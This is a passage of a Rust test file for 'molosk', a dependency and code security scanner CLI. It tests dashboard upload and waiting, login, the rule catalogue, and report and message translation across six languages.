fn upload_waits_for_the_platform_analysis() {
    let cfg = tmp("wait");
    let m = mock();
    let scan = |project: &str, extra: &[&str]| {
        run(molosk(&cfg).env("MOLOSK_OSV_URL", &m.url).env("MOLOSK_SERVER", &m.url).env("MOLOSK_TOKEN", token()).env("MOLOSK_LANG", "en").args(["scan", "--upload", "--project", project]).args(extra).arg(fixture("clean")))
    };
    let asked = |project: &str| m.count("GET", &format!("/api/v1/scans/{project}"));

    // queued, running, done: the summary comes on stderr and the report stays alone on stdout
    let (code, out, err) = scan("wait-queue", &["--format", "json"]);
    assert_eq!(code, 0, "{err}");
    assert!(serde_json::from_str::<Value>(&out).is_ok(), "only the report on stdout");
    assert_eq!(asked("wait-queue"), 3);
    for needle in ["results sent to the dashboard", "waiting for the platform to finish the analysis (up to 30 min", "in the queue, position 2", "platform analysis finished in", "reputation 87/100 (needs attention)", "libraries: 3 public, 1 private", "1 with open vulnerabilities"] {
        assert!(err.contains(needle), "missing {needle:?} in: {err}");
    }
    assert!(!err.contains('\r') && !err.contains('\x1b'), "no terminal control in a log: {err:?}");
    for r in m.seen().iter().filter(|r| r.path.starts_with("/api/v1/scans/")) {
        assert_eq!(r.auth.as_deref(), Some(format!("Bearer {}", token()).as_str()));
    }

    // --no-wait: leaves right after the delivery
    let (code, _, err) = scan("wait-skip", &["--no-wait"]);
    assert_eq!(code, 0, "{err}");
    assert!(err.contains("results sent to the dashboard") && !err.contains("waiting"), "{err}");
    assert_eq!(asked("wait-skip"), 0);

    // the analysis did not end well: exit code 4, with the results already delivered
    for (project, text) in [("wait-failed", "the platform could not finish the analysis"), ("wait-canceled", "the analysis was canceled"), ("wait-gone", "the scan was deleted from the dashboard")] {
        let (code, out, err) = scan(project, &[]);
        assert_eq!(code, 4, "{project}: {err}");
        assert!(out.contains("VERDICT") && err.contains("results sent") && err.contains(text), "{project}: {err}");
    }
    let (code, _, err) = scan("wait-slow", &["--wait-timeout", "2s"]);
    assert_eq!(code, 4, "{err}");
    assert!(err.contains("did not finish the analysis in 2 s") && err.contains("--no-wait") && err.contains("analyzing the libraries: 40% (2 of 5)"), "{err}");

    // a temporary failure is tried again
    let (code, _, err) = scan("wait-flaky", &[]);
    assert_eq!(code, 0, "{err}");
    assert_eq!(asked("wait-flaky"), 2);

    // a dashboard that does not report the progress: a warning, not an error
    for project in ["wait-old", "wait-odd"] {
        let (code, _, err) = scan(project, &[]);
        assert_eq!(code, 0, "{project}: {err}");
        assert!(err.contains("does not report the progress"), "{project}: {err}");
        assert_eq!(asked(project), 1);
    }

    // a failed gate keeps its exit code, and the wait still happens
    let (code, _, err) = run(molosk(&cfg).env("MOLOSK_OSV_URL", &m.url).env("MOLOSK_SERVER", &m.url).env("MOLOSK_TOKEN", token()).args(["scan", "--upload", "--project", "wait-gate", "--fail-on", "minor", "--lang", "en"]).arg(fixture("suspicious-node")));
    assert_eq!(code, 1, "{err}");
    assert_eq!(asked("wait-gate"), 1);

    // usage errors come before the scan
    for bad in [&["--wait-timeout", "soon"][..], &["--wait-timeout", "0"], &["--wait-timeout", "5m", "--no-wait"]] {
        let before = m.count("POST", "/api/v1/ingest");
        let (code, out, _) = scan("wait-usage", bad);
        assert_eq!((code, out.as_str(), m.count("POST", "/api/v1/ingest")), (2, "", before), "{bad:?}");
    }
    let (code, _, _) = run(molosk(&cfg).args(["scan", "--no-wait"]).arg(fixture("clean")));
    assert_eq!(code, 2, "--no-wait only makes sense with --upload");
}

#[test]
fn login_stores_credentials_outside_the_project() {
    let cfg = tmp("login");
    let m = mock();
    let (code, _, err) = run(molosk(&cfg).args(["login", "--server", &m.url, "--token", &format!("mlk_{}", "x".repeat(40))]));
    assert_eq!(code, 4, "token rejected by the server");
    assert!(err.contains("401"), "{err}");
    assert!(!cfg.join("config.toml").exists());
    let (code, _, _) = run(molosk(&cfg).args(["login", "--server", &m.url, "--token", "abc"]));
    assert_eq!(code, 2, "invalid token format");

    let (code, out, err) = run(molosk(&cfg).args(["login", "--server", &m.url, "--token", &token()]));
    assert_eq!(code, 0, "{err}");
    assert!(out.contains("Ana <ana@example.com>"), "{out}");
    let saved = std::fs::read_to_string(cfg.join("config.toml")).unwrap();
    assert!(saved.contains(&token()) && saved.contains(&m.url));

    // the upload now uses the stored access
    let (code, _, err) = run(molosk(&cfg).env("MOLOSK_OSV_URL", &m.url).args(["scan", "--upload"]).arg(fixture("clean")));
    assert_eq!(code, 0, "{err}");
    assert_eq!(m.count("POST", "/api/v1/ingest"), 1);
    assert!(!fixture("clean").join("molosk.toml").exists(), "nothing is written to the project");

    let (code, out, _) = run(molosk(&cfg).arg("logout"));
    assert_eq!(code, 0);
    assert!(out.contains("removido") && !cfg.join("config.toml").exists());
    let (_, out, _) = run(molosk(&cfg).arg("logout"));
    assert!(out.contains("Não havia"));
}

#[test]
fn init_rules_and_version() {
    let cfg = tmp("init");
    let (code, out, _) = run(molosk(&cfg).arg("init").arg(&cfg));
    assert_eq!(code, 0);
    assert!(out.contains("molosk.toml"));
    let text = std::fs::read_to_string(cfg.join("molosk.toml")).unwrap();
    assert!(text.contains("private") && text.contains("[gate]") && !text.contains("token ="));
    let (code, _, err) = run(molosk(&cfg).arg("init").arg(&cfg));
    assert_eq!(code, 2);
    assert!(err.contains("já existe"));
    let (code, _, _) = run(molosk(&cfg).arg("init").arg(&cfg).arg("--force"));
    assert_eq!(code, 0);
    // the generated template is accepted by scan
    let (code, _, err) = run(molosk(&cfg).args(["scan", "--offline"]).arg(&cfg));
    assert_eq!(code, 0, "{err}");

    let (code, out, _) = run(molosk(&cfg).args(["rules", "--format", "json"]));
    assert_eq!(code, 0);
    let cat: Value = serde_json::from_str(&out).unwrap();
    // the 84 rules of the platform catalog and the ones only the scanner has
    let total = cat["rules"].as_array().unwrap().len();
    assert!(total > 84, "{total}");
    let (_, out, _) = run(molosk(&cfg).arg("rules"));
    assert!(out.contains(&format!("{total} regras")) && out.contains("S001") && out.contains("C014"));

    // the catalog can be cut by selector, standard and language
    let ids = |args: &[&str]| -> Vec<String> {
        let (code, out, err) = run(molosk(&cfg).args(["rules", "--format", "json"]).args(args));
        assert_eq!(code, 0, "{args:?}: {err}");
        let cat: Value = serde_json::from_str(&out).unwrap();
        cat["rules"].as_array().unwrap().iter().map(|r| r["id"].as_str().unwrap().to_string()).collect()
    };
    assert_eq!(ids(&["--select", "S001,C014"]), ["S001", "C014"]);
    let bugs = ids(&["--select", "type:bug"]);
    assert!(bugs.len() > 5 && bugs.iter().all(|id| id.starts_with('B')), "{bugs:?}");
    let injection = ids(&["--tag", "cwe-89"]);
    assert!(injection.contains(&"V003".to_string()) && injection.len() < 12, "{injection:?}");
    // a standard named whole picks every item of it
    assert!(ids(&["--tag", "owasp"]).len() > ids(&["--tag", "owasp-a03"]).len());
    let python = ids(&["--language", "Python"]);
    assert!(python.contains(&"S001".to_string()) && python.len() < total, "{python:?}");
    // a rule about Dockerfiles says nothing of Python, and one about tests of C# nothing of Terraform
    assert!(ids(&["--language", "terraform"]).len() < python.len());
    assert_eq!(ids(&["--language", "py"]), python);
    let (code, _, err) = run(molosk(&cfg).args(["rules", "--tag", "no-such-standard"]));
    assert_eq!(code, 2);
    assert!(err.contains("nenhuma regra corresponde"), "{err}");
    let (code, _, err) = run(molosk(&cfg).args(["rules", "--language", "klingon"]));
    assert_eq!(code, 2);
    assert!(err.contains("klingon"), "{err}");
    let (code, out, _) = run(molosk(&cfg).args(["rules", "--languages"]));
    assert_eq!(code, 0);
    for name in ["JavaScript", "Python", "Java", "Kotlin", "Go", "PHP", "Ruby", "Swift", "C++", "Dockerfile", "Terraform", "Kubernetes"] {
        assert!(out.contains(name), "{name}: {out}");
    }
    let (_, out, _) = run(molosk(&cfg).args(["rules", "--languages", "--format", "json"]));
    let langs: Value = serde_json::from_str(&out).unwrap();
    assert!(langs["languages"].as_array().unwrap().iter().any(|l| l["id"] == "java" && l["rules"].as_u64().unwrap() > 0));

    let (code, out, _) = run(molosk(&cfg).arg("version"));
    assert_eq!(code, 0);
    assert!(out.starts_with(&format!("molosk {}", env!("CARGO_PKG_VERSION"))));
    let (code, out, _) = run(molosk(&cfg).arg("--help"));
    assert_eq!(code, 0);
    assert!(out.contains("Uso:") && out.contains("Comandos") && out.contains("scan"));

    // usage and scan errors
    let (code, _, _) = run(molosk(&cfg).args(["scan", "--offline", "--fail-on", "gravissimo"]).arg(&cfg));
    assert_eq!(code, 2);
    let (code, _, err) = run(molosk(&cfg).args(["scan", "--offline"]).arg(cfg.join("nao-existe")));
    assert_eq!(code, 3);
    assert!(err.contains("pasta não encontrada"), "{err}");
    std::fs::write(cfg.join("molosk.toml"), "token = \"mlk_x\"\n").unwrap();
    let (code, _, err) = run(molosk(&cfg).args(["scan", "--offline"]).arg(&cfg));
    assert_eq!(code, 2, "molosk.toml with an unknown field is a configuration error: {err}");
}

// ---------- languages ----------

/// End of the last line of the text report: identifies the output language.
const LAST_LINE: [(&str, &str); 6] = [
    ("en", "No code left this machine."),
    ("pt-BR", "Nenhum código saiu desta máquina."),
    ("es", "Ningún código salió de esta máquina."),
    ("de", "Kein Code hat diesen Rechner verlassen."),
    ("fr", "Aucun code n'a quitté cette machine."),
    ("zh-CN", "没有任何代码离开本机。"),
];

fn report_lang(out: &str) -> &'static str {
    let found: Vec<&str> = LAST_LINE.iter().filter(|(_, end)| out.trim_end().ends_with(end)).map(|(code, _)| *code).collect();
    assert_eq!(found.len(), 1, "output language undetermined ({found:?}):\n{out}");
    found[0]
}

#[test]
fn language_selection_order() {
    let cfg = tmp("idioma");
    let dir = fixture("clean");
    let scan = |c: &mut Command| {
        let (code, out, err) = run(c.args(["scan", "--offline"]).arg(&dir));
        assert_eq!(code, 0, "{err}");
        report_lang(&out)
    };

    // --lang, in any position and in the accepted spellings
    assert_eq!(scan(molosk_no_lang(&cfg).args(["--lang", "en"])), "en");
    for (value, want) in [("pt-BR", "pt-BR"), ("pt", "pt-BR"), ("pt_BR", "pt-BR"), ("en", "en"), ("en-US", "en"), ("EN_us", "en"), ("es", "es"), ("es-ES", "es"), ("es_MX.UTF-8", "es"), ("de", "de"), ("de_AT.UTF-8", "de"), ("fr", "fr"), ("fr-CA", "fr"), ("zh", "zh-CN"), ("zh-CN", "zh-CN"), ("zh-Hans", "zh-CN")] {
        let (code, out, err) = run(molosk_no_lang(&cfg).args(["scan", "--offline", "--lang", value]).arg(&dir));
        assert_eq!(code, 0, "--lang {value}: {err}");
        assert_eq!(report_lang(&out), want, "--lang {value}");
    }
    let (_, out, _) = run(molosk_no_lang(&cfg).args(["scan", "--offline", "--lang=es"]).arg(&dir));
    assert_eq!(report_lang(&out), "es");

    // MOLOSK_LANG; the option beats the variable
    assert_eq!(scan(molosk_no_lang(&cfg).env("MOLOSK_LANG", "es")), "es");
    assert_eq!(scan(molosk_no_lang(&cfg).env("MOLOSK_LANG", "en_US")), "en");
    assert_eq!(scan(molosk_no_lang(&cfg).env("MOLOSK_LANG", "es").args(["--lang", "en"])), "en");
    assert_eq!(scan(molosk_no_lang(&cfg).env("MOLOSK_LANG", "en").args(["--lang", "pt-BR"])), "pt-BR");

    // the system language does not count: without a choice, everything is in English
    assert_eq!(scan(&mut molosk_no_lang(&cfg)), "en");
    assert_eq!(scan(molosk_no_lang(&cfg).env("LANG", "pt_BR.UTF-8")), "en");
    assert_eq!(scan(molosk_no_lang(&cfg).env("LANG", "es_ES.UTF-8").env("LC_ALL", "de_DE.UTF-8")), "en");
    assert_eq!(scan(molosk_no_lang(&cfg).env("LANG", "es_ES.UTF-8").env("MOLOSK_LANG", "")), "en", "an empty variable counts as absent");
}

#[test]
fn language_from_molosk_toml() {
    let cfg = tmp("idioma-toml");
    let proj = cfg.join("projeto");
    std::fs::create_dir_all(&proj).unwrap();
    std::fs::write(proj.join("app.py"), "def soma(a, b):\n    return a + b\n").unwrap();
    std::fs::write(proj.join("molosk.toml"), "lang = \"fr\"\n").unwrap();
    let scan = |c: &mut Command| {
        let (code, out, err) = run(c.args(["scan", "--offline"]).arg(&proj));
        assert_eq!(code, 0, "{err}");
        report_lang(&out)
    };
    // the molosk.toml of the scanned folder applies
    assert_eq!(scan(&mut molosk_no_lang(&cfg)), "fr");
    // the variable and the option beat the file
    assert_eq!(scan(molosk_no_lang(&cfg).env("MOLOSK_LANG", "es")), "es");
    assert_eq!(scan(molosk_no_lang(&cfg).args(["--lang", "pt"])), "pt-BR");
    assert_eq!(scan(&mut molosk(&cfg)), "pt-BR");

    // for the other commands the molosk.toml of the current folder applies
    std::fs::write(proj.join("molosk.toml"), "lang = \"pt-BR\"\n").unwrap();
    let (code, out, _) = run(molosk_no_lang(&cfg).current_dir(&proj).arg("rules"));
    assert_eq!(code, 0);
    assert!(out.contains("Catálogo de regras do Molosk"), "{}", out.chars().take(200).collect::<String>());
    let (_, out, _) = run(molosk_no_lang(&cfg).current_dir(&proj).arg("--help"));
    assert!(out.contains("Uso:") && out.contains("Comandos"), "{out}");
    let (_, out, _) = run(molosk_no_lang(&cfg).current_dir(&proj).args(["--lang", "es", "rules"]));
    assert!(out.contains("Catálogo de reglas de Molosk"));

    // unknown language in the file: usage error, with the reason
    std::fs::write(proj.join("molosk.toml"), "lang = \"it\"\n").unwrap();
    let (code, out, err) = run(molosk_no_lang(&cfg).args(["scan", "--offline"]).arg(&proj));
    assert_eq!(code, 2, "{err}");
    assert!(out.is_empty());
    assert!(err.contains("unknown language: \"it\" in molosk.toml") && err.contains("en, pt-BR, es, de, fr or zh-CN"), "{err}");
    let (code, _, err) = run(molosk_no_lang(&cfg).current_dir(&proj).arg("rules"));
    assert_eq!(code, 2);
    assert!(err.contains("\"it\"") && err.contains("molosk.toml"), "{err}");
    // with the option or the variable, the file's value is not even read
    let (code, out, _) = run(molosk_no_lang(&cfg).args(["scan", "--offline", "--lang", "es"]).arg(&proj));
    assert_eq!(code, 0);
    assert_eq!(report_lang(&out), "es");
    let (code, _, _) = run(molosk_no_lang(&cfg).env("MOLOSK_LANG", "en").current_dir(&proj).arg("rules"));
    assert_eq!(code, 0);
}

#[test]
fn unknown_language_is_a_usage_error() {
    let cfg = tmp("idioma-invalido");
    let dir = fixture("clean");
    let (code, out, err) = run(molosk(&cfg).args(["scan", "--offline", "--lang", "it"]).arg(&dir));
    assert_eq!(code, 2);
    assert!(out.is_empty(), "nothing is scanned: {out}");
    assert!(err.contains("molosk: erro: idioma inválido: \"it\" em --lang (use en, pt-BR, es, de, fr ou zh-CN)"), "{err}");
    let (code, _, err) = run(molosk(&cfg).args(["--lang=klingon", "rules"]));
    assert_eq!(code, 2);
    assert!(err.contains("\"klingon\"") && err.contains("--lang"), "{err}");

    let (code, out, err) = run(molosk_no_lang(&cfg).env("MOLOSK_LANG", "xx").args(["scan", "--offline"]).arg(&dir));
    assert_eq!(code, 2);
    assert!(out.is_empty());
    assert!(err.contains("\"xx\"") && err.contains("MOLOSK_LANG"), "{err}");
    // the error is printed in the best valid language left
    let (code, _, err) = run(molosk_no_lang(&cfg).env("MOLOSK_LANG", "es").args(["scan", "--offline", "--lang", "it"]).arg(&dir));
    assert_eq!(code, 2);
    assert!(err.contains("molosk: error: idioma no válido: \"it\" en --lang"), "{err}");
    let (code, _, err) = run(molosk_no_lang(&cfg).env("MOLOSK_LANG", "xx").arg("version"));
    assert_eq!(code, 2);
    assert!(err.contains("molosk: error: unknown language: \"xx\" in MOLOSK_LANG"), "{err}");
    // --lang without a value is clap's own usage error
    let (code, _, _) = run(molosk(&cfg).args(["rules", "--lang"]));
    assert_eq!(code, 2);
}

/// Every language gives a complete report, help and banners, with the same data and nothing left in English.
#[test]
fn every_language_is_complete() {
    let cfg = tmp("languages");
    let dir = fixture("suspicious-node");
    let json_of = |lang: &str| -> Value { serde_json::from_str(&run(molosk(&cfg).args(["scan", "--offline", "--format", "json", "--lang", lang]).arg(&dir)).1).unwrap() };
    let english = json_of("en");
    let check = &|lang: &str| {
        let (code, out, err) = run(molosk(&cfg).args(["scan", "--offline", "--lang", lang, "--banner", "all", "--banner-dir"]).arg(cfg.join(lang)).arg(&dir));
        assert_eq!(code, 0, "{lang}: {err}");
        assert_eq!(report_lang(&out), lang);
        assert!(out.contains("suspicious-node") && out.contains("S061") && !out.contains("Tr0ub4dor"), "{lang}: {out}");
        assert_eq!(machine_part(&json_of(lang)), machine_part(&english), "{lang}: the data changed with the language");
        let (_, html, _) = run(molosk(&cfg).args(["scan", "--offline", "--format", "html", "--lang", lang]).arg(&dir));
        assert!(html.contains(&format!("<html lang=\"{lang}\">")), "{lang}");
        let (code, help, _) = run(molosk(&cfg).args(["scan", "--help", "--lang", lang]));
        assert!(code == 0 && help.contains("--no-wait") && help.contains("--wait-timeout"), "{lang}: {help}");
        if lang != "en" {
            for leftover in ["RATINGS (", "Install script", "suspicious signal", "not looked up"] {
                assert!(!out.contains(leftover), "{lang}: leftover {leftover:?} in:\n{out}");
            }
            let hero = std::fs::read_to_string(cfg.join(lang).join("molosk-hero.svg")).unwrap();
            assert!(!hero.contains("GUARDED BY MOLOSK") && !hero.contains("Vulnerabilities"), "{lang}: {hero}");
        }
    };
    std::thread::scope(|s| {
        for (lang, _) in LAST_LINE {
            s.spawn(move || check(lang));
        }
    });
}

/// Strips the free-text fields, which follow the language, from the JSON; what is left is the machine contract.
fn machine_part(report: &Value) -> Value {
    let mut r = report.clone();
    for key in ["verdict", "note", "capabilities", "scannedAt", "durationMs"] {
        r.as_object_mut().unwrap().remove(key);
    }
    r["vulnerabilities"].as_object_mut().unwrap().remove("reason");
    r["gate"].as_object_mut().unwrap().remove("reasons");
    for f in r["findings"].as_array_mut().unwrap() {
        for key in ["title", "group", "detail", "snippet"] {
            f.as_object_mut().unwrap().remove(key);
        }
    }
    r
}

fn keys(v: &Value) -> Vec<String> {
    v.as_object().unwrap().keys().cloned().collect()
}

#[test]
fn scan_in_english_and_spanish() {
    let cfg = tmp("idiomas-scan");
    let dir = fixture("suspicious-node");
    let scan = |lang: &str, extra: &[&str]| run(molosk(&cfg).args(["scan", "--offline", "--lang", lang]).args(extra).arg(&dir));

    // ----- text -----
    let (code, pt, _) = scan("pt-BR", &[]);
    assert_eq!(code, 0);
    for needle in ["NOTAS (A é a melhor, E a pior)", "MÉTRICAS", "ACHADOS (", "Comportamentos suspeitos", "Script de instalação usa rede, shell ou execução dinâmica", "DEPENDÊNCIAS (", "privada (não consultada)", "modo offline", "VEREDITO", "sinal(is) suspeito(s)"] {
        assert!(pt.contains(needle), "pt-BR: missing {needle:?} in:\n{pt}");
    }
    let (code, en, _) = scan("en", &[]);
    assert_eq!(code, 0);
    for needle in [
        "the watchdog for your libraries",
        "Project:  suspicious-node",
        "RATINGS (A is the best, E the worst)",
        "Maintainability",
        "METRICS",
        "Files analyzed: 3",
        "FINDINGS (",
        "Suspicious behaviors",
        "Install script uses network, shell or dynamic execution",
        "[install]",
        "uses network",
        "[hidden]",
        "Code smells",
        "DEPENDENCIES (",
        "private (not looked up)",
        "local (path or git)",
        "Vulnerabilities not looked up: offline mode",
        "VERDICT",
        "suspicious signal(s); the most severe:",
        "No code left this machine.",
    ] {
        assert!(en.contains(needle), "en: missing {needle:?} in:\n{en}");
    }
    let (code, es, _) = scan("es", &[]);
    assert_eq!(code, 0);
    for needle in [
        "el perro guardián de sus bibliotecas",
        "Proyecto: suspicious-node",
        "NOTAS (A es la mejor, E la peor)",
        "Mantenibilidad",
        "Archivos analizados: 3",
        "HALLAZGOS (",
        "Comportamientos sospechosos",
        "El script de instalación usa red, shell o ejecución dinámica",
        "[instalación]",
        "DEPENDENCIAS (",
        "privada (no consultada)",
        "Vulnerabilidades no consultadas: modo sin conexión",
        "VEREDICTO",
        "señal(es) sospechosa(s); la más grave:",
        "Ningún código salió de esta máquina.",
    ] {
        assert!(es.contains(needle), "es: missing {needle:?} in:\n{es}");
    }
    // no Portuguese left over in the translations; ids, files and lines are the same
    for (lang, out) in [("en", &en), ("es", &es)] {
        for leftover in ["VEREDITO", "ACHADOS", "Nenhum", "não", "Gravidade", "Segurança", "Dependência", "biblioteca(s) privada(s): nunca consultadas fora desta"] {
            assert!(!out.contains(leftover), "{lang}: leftover {leftover:?} in:\n{out}");
        }
        for same in ["S061", "S060", "S052", "V002", "V004", "B001", "scripts/setup.js:", "src/index.js:10", "lodash", "@acme/"] {
            assert!(out.contains(same), "{lang}: missing {same:?}");
        }
        assert!(!out.contains("Tr0ub4dor"));
    }
    assert!(!en.contains("Proyecto") && !es.contains("Project:"));

    // ----- gates: same exit codes, translated messages -----
    let (code, out, _) = scan("en", &["--fail-on", "critical"]);
    assert_eq!(code, 1);
    assert!(out.contains("QUALITY GATE: FAILED") && out.contains("finding(s) with severity critical or worse"), "{out}");
    let (code, out, _) = scan("es", &["--fail-on", "critical"]);
    assert_eq!(code, 1);
    assert!(out.contains("PUERTA DE CALIDAD: NO SUPERADA") && out.contains("hallazgo(s) con gravedad crítica o peor"), "{out}");
    let (code, _, err) = scan("en", &["--fail-on-rating", "D", "--format", "json", "--output", cfg.join("gate.json").to_str().unwrap()]);
    assert_eq!(code, 1);
    assert!(err.contains("molosk: report written to") && err.contains("molosk: quality gate failed: suspicion rating is D (limit: D or worse)"), "{err}");
    let (code, _, _) = scan("es", &["--fail-on", "blocker"]);
    assert_eq!(code, 0);

    // ----- JSON: same machine contract; only the free text changes -----
    let json_in = |lang: &str| -> Value {
        let (code, out, err) = scan(lang, &["--format", "json"]);
        assert_eq!(code, 0, "{err}");
        serde_json::from_str(&out).unwrap()
    };
    let (jp, je, js) = (json_in("pt-BR"), json_in("en"), json_in("es"));
    for (lang, j) in [("en", &je), ("es", &js)] {
        assert_eq!(j["schema"], "molosk.report/1");
        assert_eq!(keys(j), keys(&jp), "{lang}: report keys");
        assert_eq!(machine_part(j), machine_part(&jp), "{lang}: the machine contract changed with the language");
        let (fp, fj) = (jp["findings"].as_array().unwrap(), j["findings"].as_array().unwrap());
        assert_eq!(fp.len(), fj.len());
        for (a, b) in fp.iter().zip(fj) {
            assert_eq!(keys(a), keys(b), "{lang}: finding keys");
            assert_ne!(a["title"], b["title"], "{lang}: title of {} was not translated", a["rule"]);
        }
        assert_eq!(j["counts"]["byType"]["suspeita"], jp["counts"]["byType"]["suspeita"]);
        assert!(j["counts"]["bySeverity"].get("blocker").is_some());
        assert_ne!(j["verdict"], jp["verdict"]);
        assert_ne!(j["vulnerabilities"]["reason"], jp["vulnerabilities"]["reason"]);
    }
    let s061 = |j: &Value| j["findings"].as_array().unwrap().iter().find(|f| f["rule"] == "S061").unwrap().clone();
    assert_eq!(s061(&jp)["title"], "Script de instalação usa rede, shell ou execução dinâmica");
    assert_eq!(s061(&jp)["group"], "Instalação");
    assert_eq!(s061(&je)["title"], "Install script uses network, shell or dynamic execution");
    assert_eq!(s061(&je)["group"], "Installation");
    assert_eq!(s061(&je)["type"], "suspeita");
    assert_eq!(s061(&js)["title"], "El script de instalación usa red, shell o ejecución dinámica");
    assert_eq!(s061(&js)["type"], "suspeita");
    assert_eq!(je["vulnerabilities"]["reason"], "offline mode: no network lookup was made");
    assert!(je["verdict"].as_str().unwrap().contains("suspicious signal(s)"));
    assert!(js["verdict"].as_str().unwrap().contains("señal(es) sospechosa(s)"));

    // ----- SARIF -----
    let sarif_in = |lang: &str| -> Value {
        let (code, out, _) = scan(lang, &["--format", "sarif"]);
        assert_eq!(code, 0);
        serde_json::from_str(&out).unwrap()
    };
    let (sp, se, ss) = (sarif_in("pt-BR"), sarif_in("en"), sarif_in("es"));
    let message = |s: &Value, rule: &str| s["runs"][0]["results"].as_array().unwrap().iter().find(|r| r["ruleId"] == rule).unwrap()["message"]["text"].as_str().unwrap().to_string();
    let rule = |s: &Value, id: &str| s["runs"][0]["tool"]["driver"]["rules"].as_array().unwrap().iter().find(|r| r["id"] == id).unwrap().clone();
    assert!(message(&sp, "V004").starts_with("Comando do sistema montado com dados variáveis"));
    assert!(message(&se, "V004").starts_with("System command built with variable data"));
    assert!(message(&ss, "V004").starts_with("Comando del sistema armado con datos variables"));
    assert_eq!(rule(&se, "S061")["shortDescription"]["text"], "Install script uses network, shell or dynamic execution");
    assert!(rule(&se, "S061")["help"]["text"].as_str().unwrap().ends_with("Type: Suspicious behavior. Severity: Critical."));
    assert!(rule(&ss, "S061")["help"]["text"].as_str().unwrap().ends_with("Tipo: Comportamiento sospechoso. Gravedad: Crítica."));
    assert!(rule(&ss, "S061")["fullDescription"]["text"].as_str().unwrap().starts_with("Instalar una biblioteca"));
    for s in [&se, &ss] {
        assert_eq!(s["version"], "2.1.0");
        let (a, b) = (sp["runs"][0]["results"].as_array().unwrap(), s["runs"][0]["results"].as_array().unwrap());
        assert_eq!(a.len(), b.len());
        for (x, y) in a.iter().zip(b) {
            for same in ["ruleId", "ruleIndex", "level", "locations", "partialFingerprints", "properties"] {
                assert_eq!(x[same], y[same], "{same}");
            }
        }
        assert_eq!(rule(s, "S061")["properties"]["molosk/type"], "suspeita");
        assert_eq!(rule(s, "S061")["properties"]["molosk/severity"], "critical");
        assert_eq!(rule(s, "S061")["properties"]["security-severity"], rule(&sp, "S061")["properties"]["security-severity"]);
    }

    // ----- HTML -----
    for (lang, attr, needles) in [
        ("pt-BR", "<html lang=\"pt-BR\">", vec!["<h2>Notas</h2>", "Por que importa", "Como corrigir", "nenhum código saiu", "Portão de qualidade: reprovado", "Gerado pelo Molosk Scanner"]),
        ("en", "<html lang=\"en\">", vec!["<h2>Ratings</h2>", "<h2>Metrics</h2>", "Why it matters", "How to fix it", "<th>Library</th>", "Quality gate: failed", "Install script uses network", "Generated by Molosk Scanner", ">install</span>"]),
        ("es", "<html lang=\"es\">", vec!["<h2>Notas</h2>", "<h2>Métricas</h2>", "Por qué importa", "Cómo corregirlo", "<th>Estado</th>", "Puerta de calidad: no superada", "El script de instalación usa red", "Generado por Molosk Scanner"]),
    ] {
        let file = cfg.join(format!("r-{lang}.html"));
        let (code, out, err) = scan(lang, &["--format", "html", "--fail-on", "critical", "-o", file.to_str().unwrap()]);
        assert_eq!(code, 1, "{err}");
        assert!(out.is_empty());
        let html = std::fs::read_to_string(&file).unwrap();
        assert!(html.starts_with("<!DOCTYPE html>") && html.contains(attr), "{lang}: lang attribute");
        for n in needles {
            assert!(html.contains(n), "{lang}: missing {n:?} in the HTML");
        }
        assert!(html.contains("S061") && html.contains("data-t=\"suspeita\"") && html.contains("class=\"sev s-critical\""), "{lang}: ids and classes do not change");
        if lang != "pt-BR" {
            assert!(!html.contains("Achados") && !html.contains("Gravidade") && !html.contains("Gerado pelo"), "{lang}: Portuguese left over in the HTML");
        }
    }
}

#[test]
fn rules_help_and_messages_in_each_language() {
    let cfg = tmp("idiomas-cli");
    // catalog: same ids, types and severities; texts in the language
    let catalog = |lang: &str| -> Value {
        let (code, out, _) = run(molosk(&cfg).args(["rules", "--format", "json", "--lang", lang]));
        assert_eq!(code, 0);
        serde_json::from_str(&out).unwrap()
    };
    let (cp, ce, cs) = (catalog("pt-BR"), catalog("en"), catalog("es"));
    let (cd, cf, cz) = (catalog("de"), catalog("fr"), catalog("zh-CN"));
    for (lang, c) in [("en", &ce), ("es", &cs), ("de", &cd), ("fr", &cf), ("zh-CN", &cz)] {
        let (a, b) = (cp["rules"].as_array().unwrap(), c["rules"].as_array().unwrap());
        assert!(a.len() > 84 && b.len() == a.len(), "{lang}: {} rules, {} in pt-BR", b.len(), a.len());
        for (x, y) in a.iter().zip(b) {
            for same in ["id", "type", "sev", "langs", "scope"] {
                assert_eq!(x[same], y[same], "{lang}: {same} of {}", x["id"]);
            }
            assert_ne!(x["why"], y["why"], "{lang}: {} has no translation", x["id"]);
            assert!(x["fix"].as_str().is_some_and(|f| !f.is_empty()) && x["fix"] != y["fix"], "{lang}: {} does not say how to fix it", x["id"]);
        }
        assert_eq!(keys(&c["types"]), keys(&cp["types"]));
        assert_eq!(keys(&c["severities"]), keys(&cp["severities"]));
        assert_eq!(c["severities"]["blocker"]["rank"], 5);
    }
    assert_eq!(cp["types"]["suspeita"]["label"], "Comportamento suspeito");
    assert_eq!(ce["types"]["suspeita"]["label"], "Suspicious behavior");
    assert_eq!(cs["types"]["suspeita"]["label"], "Comportamiento sospechoso");
    assert_eq!(ce["rules"][0]["title"], "Runs code decoded at run time");
    assert_eq!(cs["ratings"]["security"]["label"], "Seguridad");

    let (_, out, _) = run(molosk(&cfg).args(["rules", "--lang", "en"]));
    // the count in the title is the one of the catalog, whatever it grows to
    let total = ce["rules"].as_array().unwrap().len();
    assert!(out.contains(&format!("Molosk rule catalog ({total} rules)")) && out.contains("S001") && out.contains("Severities") && out.contains("Dynamic execution") && !out.contains("Gravidades"), "{}", &out[..300]);
    let (_, out, _) = run(molosk(&cfg).args(["rules", "--lang", "es"]));
    assert!(out.contains(&format!("Catálogo de reglas de Molosk ({total} reglas)")) && out.contains("Gravedades") && out.contains("Ejecución dinámica"));

    // help
    let (code, out, _) = run(molosk(&cfg).args(["--lang", "en", "--help"]));
    assert_eq!(code, 0);
    assert!(out.contains("Usage:") && out.contains("Commands:") && out.contains("Options:") && out.contains("the watchdog for your libraries") && out.contains("List the rule catalog") && out.contains("--lang <LANGUAGE>"), "{out}");
    let (code, out, _) = run(molosk(&cfg).args(["scan", "--help", "--lang", "es"]));
    assert_eq!(code, 0);
    assert!(out.contains("Uso:") && out.contains("Opciones:") && out.contains("Argumentos:") && out.contains("Carpeta a analizar") && out.contains("--output <ARCHIVO>") && out.contains("--fail-on <GRAVEDAD>") && out.contains("Idioma de la salida"), "{out}");
    let (_, out, _) = run(molosk(&cfg).args(["scan", "--help"]));
